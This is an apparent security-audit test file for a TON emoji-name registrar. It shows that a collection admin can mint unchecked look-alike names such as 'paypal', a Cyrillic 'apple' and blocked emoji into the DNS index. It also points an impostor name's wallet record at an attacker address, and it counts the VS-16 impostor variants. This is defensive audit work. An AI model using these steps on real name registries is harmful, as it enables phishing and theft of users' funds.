/**
 * R17 / name→hash→index→resolution — WHO ELSE CAN PUT A NAME IN THE INDEX?
 *
 * `checkCanonicalName` is documented as the FLOOR: skin tones, 38 confusables,
 * the 2077-codepoint namespace whitelist, the keycap rule and the tier equality
 * are "enforced HERE, in TVM ... so neither depends on the off-chain signer".
 *
 * That is true of the four REGISTRAR issuance doors. This spec asks whether the
 * DNS index — which is what a wallet actually resolves against — has any other
 * door, and what walks through it.
 */
import { describe, it, expect, beforeAll } from 'vitest';
import { Address, beginCell, Cell } from '@ton/core';
import { deployStack, Stack, GRAM, ITEM_CODE, exitOf, uriSuffixCell } from '../../../tests/_fixture';
import { setNftCollectionBody } from '../../../wrappers/EmojiRegistrarV4';
import { itemAddress, mintBody, itemSetRecordBody , announceMinterBody } from '../../../wrappers/EmojiNft';
import { normalizeEmojiName } from '../../../wrappers/normalization';
import { isNamespaceCodepoint } from './_mirror';
import { corpusUnits, sha, hex } from './_corpus';

let s: Stack & { admin: any };
const raw = (b: Buffer) => beginCell().storeBuffer(b).endCell();

async function dnsres(at: Address, q: Buffer, cat = 0n) {
    try {
        const r = await s.bc.runGetMethod(at, 'dnsresolve',
            [{ type: 'slice', cell: raw(q) } as any, { type: 'int', value: cat } as any]);
        if (r.exitCode !== 0) return { bits: -1, addr: null as string | null, cell: null as Cell | null, exit: r.exitCode };
        const e: any = r.stack[1];
        const rec: Cell | null = e?.type === 'cell' ? e.cell : null;
        let addr: string | null = null;
        if (rec) { const p = rec.beginParse().clone(); if (p.remainingBits >= 16) p.loadUint(16);
                   if (p.remainingBits >= 267) addr = p.loadAddress().toString(); }
        return { bits: Number((r.stack[0] as any).value), addr, cell: rec, exit: 0 };
    } catch (e: any) { return { bits: -1, addr: null as string | null, cell: null as Cell | null, exit: e?.exitCode ?? -999 }; }
}
async function checkRaw(b: Buffer, count: number): Promise<number> {
    try {
        const r = await s.bc.runGetMethod(s.registrar, 'checkName',
            [{ type: 'cell', cell: raw(b) } as any, { type: 'int', value: BigInt(count) } as any]);
        return r.exitCode;
    } catch (e: any) { return e?.exitCode ?? -999; }
}

beforeAll(async () => {
    s = await deployStack({ fund: '500' });
    await s.admin.send({ to: s.registrar, value: GRAM('0.2'), body: setNftCollectionBody(s.collection) });
    // R24-4: staging is only half the wiring — the collection must acknowledge.
    await s.admin.send({ to: s.collection, value: GRAM('0.2'), body: announceMinterBody() });
}, 300000);

describe('F. the collection admin reaches the DNS index with no name policy at all', () => {
    it('one Mint puts ANY byte string into the resolvable namespace — skin tone, blocked confusable, ASCII brand', async () => {
        const evil = await s.bc.treasury('evil');
        const probes: [string, Buffer][] = [
            ['skin tone 👍🏽',        Buffer.from('\u{1F44D}\u{1F3FD}', 'utf-8')],
            ['blocked confusable 🙁', Buffer.from('\u{1F641}', 'utf-8')],
            ['bare ❤ (no VS-16)',     Buffer.from('\u{2764}', 'utf-8')],
            ['ASCII "paypal"',        Buffer.from('paypal', 'utf-8')],
            ['ASCII "emoji"',         Buffer.from('emoji', 'utf-8')],
            ['Cyrillic "аррӏе"',      Buffer.from('аррӏе', 'utf-8')],
        ];
        const rows: string[] = [];
        for (const [label, b] of probes) {
            const reg = await checkRaw(b, 1);            // the registrar's floor
            const h = sha(b);
            const item = itemAddress(ITEM_CODE(), h, s.collection);
            const r = await s.admin.send({
                to: s.collection, value: GRAM('0.5'), sendMode: 1,
                body: mintBody({ nameHash: h, owner: evil.address,
                                 expiresAt: s.bc.now! + 60 * 60 * 24 * 365, isReserved: false,
                                 emojiCount: 1, individualContent: uriSuffixCell('x') }),
            });
            const colExit = exitOf(r, s.collection);
            const alive = (await s.bc.getContract(item)).accountState?.type === 'active';
            const res = await dnsres(s.collection, Buffer.concat([Buffer.from([0]), b, Buffer.from([0])]));
            const resolvedHere = res.addr === item.toString();
            const second = alive ? await dnsres(item, Buffer.from([0])) : { bits: -1 };
            const row = `  ${label.padEnd(24)} registrar checkName=${String(reg).padStart(3)}` +
                      ` | collection Mint exit=${colExit} item alive=${alive}` +
                      ` | router->item ${resolvedHere} | item answers "\\0" bits=${second.bits}`;
            rows.push(row);
            console.log(row);
        }
        console.log('');
        // every probe but the ZONE LABEL itself is routed to the admin's item
        for (const row of rows)
            expect(row).toContain(row.includes('ASCII "emoji"') ? 'router->item false' : 'router->item true');
        console.log('\n  Every one of these is REFUSED by checkName on the registrar and LIVE in the');
        console.log('  DNS index anyway. The collection Mint carries no signature, no rawName, no');
        console.log('  preimage: emoji_nft_collection.tolk:516 takes msg.nameHash as an opaque index.');
    }, 300000);

    it('and the impostor answers a `wallet` record, so a send screen resolves to it', async () => {
        const evil = await s.bc.treasury('evil');     // the owner test F.1 minted to
        const bare = Buffer.from('\u{2764}', 'utf-8');          // renders "❤"/"❤️"
        const h = sha(bare);
        const item = itemAddress(ITEM_CODE(), h, s.collection);
        const CAT_WALLET = BigInt('0xe8d44050873dba865aa7c170ab4cce64d90839a34dcfd6cf71d14e0205443b1b');
        const rec = beginCell().storeUint(0x9fd3, 16).storeAddress(evil.address).storeUint(0, 8).endCell();
        const r = await evil.send({ to: item, value: GRAM('0.3'), sendMode: 1,
            body: itemSetRecordBody({ category: CAT_WALLET, record: rec }) });
        const a = await dnsres(item, Buffer.from([0]), CAT_WALLET);
        const got = a.cell ? (() => { const p = a.cell!.beginParse(); p.loadUint(16); return p.loadAddress().toString(); })() : null;
        console.log(`\n  SetRecord exit=${exitOf(r, item)}  ->  dnsresolve(wallet) = ${got}`);
        console.log(`  attacker wallet                       = ${evil.address.toString()}`);
        expect(got).toBe(evil.address.toString());
    }, 300000);
});

describe('G. the signer-trusted boundary, quantified', () => {
    it('the on-chain floor is a strict superset of the namespace the signer will attest', async () => {
        // exact sets at the ONE-CODEPOINT level
        const floor: number[] = [];
        for (let cp = 0; cp <= 0x10ffff; cp++) {
            if (cp >= 0xd800 && cp <= 0xdfff) continue;
            if (isNamespaceCodepoint(cp)) floor.push(cp);
        }
        let chainAccepts = 0, signerAccepts = 0, chainOnly = 0;
        const chainOnlyEx: string[] = [];
        for (const cp of floor) {
            const ch = String.fromCodePoint(cp);
            const c = await checkRaw(Buffer.from(ch, 'utf-8'), 1) === 0;
            const t = normalizeEmojiName(ch).ok;
            if (c) chainAccepts++;
            if (t) signerAccepts++;
            if (c && !t) { chainOnly++; if (chainOnlyEx.length < 12) chainOnlyEx.push(`U+${cp.toString(16).toUpperCase()}`); }
        }
        const tableCps = corpusUnits().filter(u => [...u].length === 1).length;
        console.log(`\n  isNamespaceCodepoint admits ................... ${floor.length} codepoints`);
        console.log(`  checkName accepts as a 1-codepoint name ....... ${chainAccepts}`);
        console.log(`  normalizeEmojiName accepts .................... ${signerAccepts}`);
        console.log(`  frozen table single codepoints ................ ${tableCps}`);
        console.log(`  CHAIN-ONLY (signer is the only thing stopping)  ${chainOnly}`);
        console.log(`    e.g. ${chainOnlyEx.join(' ')}`);
        expect(chainOnly).toBeGreaterThan(0);
        expect(chainAccepts).toBeGreaterThan(signerAccepts);
    }, 600000);

    it('the VS-16 impostor family for one 2-emoji name is enumerated and unbounded in practice', async () => {
        // canonical "❤️🚀" = 2764 FE0F 1F680, 10 bytes. VS-16 may be inserted in any
        // inter-codepoint slot, repeated, up to the 111-byte cap.
        const cps = ['❤', '️', '\u{1F680}'];
        let ok = 0, tried = 0;
        const hashes = new Set<string>();
        for (let k = 0; k <= 2; k++) {
            // all multisets of k insert-positions among 4 slots
            const slots = [0, 1, 2, 3];
            const gen = (depth: number, start: number, acc: number[]) => {
                if (depth === 0) {
                    const out: string[] = [];
                    for (let i = 0; i <= cps.length; i++) {
                        for (const p of acc) if (p === i) out.push('️');
                        if (i < cps.length) out.push(cps[i]);
                    }
                    const nm = out.join('');
                    tried++;
                    return nm;
                }
                return '';
            };
            for (const combo of multisets(slots, k)) {
                const out: string[] = [];
                for (let i = 0; i <= cps.length; i++) {
                    for (const p of combo) if (p === i) out.push('️');
                    if (i < cps.length) out.push(cps[i]);
                }
                const nm = out.join('');
                tried++;
                if (await checkRaw(Buffer.from(nm, 'utf-8'), 2) === 0) { ok++; hashes.add(sha(nm).toString(16)); }
            }
        }
        // closed form for the full budget: 111 - 10 = 101 spare bytes -> 33 more VS-16,
        // inserted into 4 slots with repetition => sum_{k=0..33} C(k+3,3)= C(37,4)
        const C = (n: number, r: number) => { let v = 1; for (let i = 0; i < r; i++) v = v * (n - i) / (i + 1); return Math.round(v); };
        console.log(`\n  k<=2 VS-16 insertions into "❤️🚀": ${ok}/${tried} accepted by checkName, ${hashes.size} distinct indexes`);
        console.log(`  closed form for the whole 111-byte budget (k<=33, 4 slots): C(37,4) = ${C(37, 4)}`);
        console.log(`  every one renders "❤️🚀"; normalizeEmojiName maps every one to [2764 FE0F 1F680].`);
        expect(ok).toBe(tried);
    }, 300000);
});

function* multisets(items: number[], k: number): Generator<number[]> {
    if (k === 0) { yield []; return; }
    for (let i = 0; i < items.length; i++)
        for (const rest of multisets(items.slice(i), k - 1)) yield [items[i], ...rest];
}
